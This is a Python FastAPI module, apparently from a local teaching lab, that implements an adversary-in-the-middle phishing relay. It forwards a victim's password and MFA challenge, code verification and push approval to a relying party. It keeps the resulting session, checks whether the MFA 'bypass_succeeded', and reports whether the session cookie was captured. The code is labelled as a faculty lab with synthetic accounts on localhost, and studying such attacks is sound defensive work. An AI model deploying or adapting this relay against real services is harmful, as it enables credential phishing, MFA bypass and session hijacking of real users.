from threading import Lock

import httpx
from fastapi import APIRouter, HTTPException

from .schemas import ChallengeRequest, PasswordLogin, VerifyRequest

router = APIRouter(prefix="/api/phish")
RP = "http://rp.localhost:8000"
_clients: dict[str, httpx.Client] = {}
_lock = Lock()


def _client(transaction_id: str) -> httpx.Client:
    with _lock:
        client = _clients.get(transaction_id)
    if client is None:
        raise HTTPException(status_code=404, detail="Unknown relay transaction")
    return client


@router.get("/health")
def health() -> dict[str, str]:
    return {"status": "ok", "service": "local-phishing-lab"}


@router.post("/password")
def relay_password(payload: PasswordLogin) -> dict[str, object]:
    client = httpx.Client(base_url=RP, trust_env=False, timeout=10)
    response = client.post("/api/auth/password", json=payload.model_dump())
    if response.status_code != 200:
        client.close()
        raise HTTPException(status_code=response.status_code, detail="Upstream login rejected")
    body = response.json()
    transaction_id = body["transaction_id"]
    with _lock:
        _clients[transaction_id] = client
    return {
        "transaction_id": transaction_id,
        "state": body["state"],
        "methods": body["methods"],
        "warning": "LOCAL FACULTY LAB - synthetic accounts only",
    }


@router.post("/{transaction_id}/challenge")
def relay_challenge(transaction_id: str, payload: ChallengeRequest) -> dict[str, object]:
    response = _client(transaction_id).post(
        f"/api/auth/{transaction_id}/challenge", json=payload.model_dump()
    )
    if response.status_code != 200:
        raise HTTPException(status_code=response.status_code, detail=response.text)
    return response.json()


@router.post("/{transaction_id}/verify")
def relay_verify(transaction_id: str, payload: VerifyRequest) -> dict[str, object]:
    client = _client(transaction_id)
    response = client.post(f"/api/auth/{transaction_id}/verify", json=payload.model_dump())
    if response.status_code != 200:
        raise HTTPException(status_code=response.status_code, detail=response.text)
    protected = client.get("/api/protected/basic")
    return {
        "upstream": response.json(),
        "bypass_succeeded": protected.status_code == 200,
        "protected_status": protected.status_code,
        "captured_cookie": client.cookies.get("mfa_lab_session") is not None,
    }


@router.post("/{transaction_id}/complete-push")
def relay_complete_push(transaction_id: str) -> dict[str, object]:
    client = _client(transaction_id)
    response = client.post(f"/api/auth/{transaction_id}/complete")
    if response.status_code != 200:
        raise HTTPException(status_code=response.status_code, detail=response.text)
    protected = client.get("/api/protected/basic")
    return {
        "upstream": response.json(),
        "bypass_succeeded": protected.status_code == 200,
    }


@router.delete("/{transaction_id}")
def close_relay(transaction_id: str) -> dict[str, str]:
    with _lock:
        client = _clients.pop(transaction_id, None)
    if client:
        client.close()
    return {"status": "closed"}
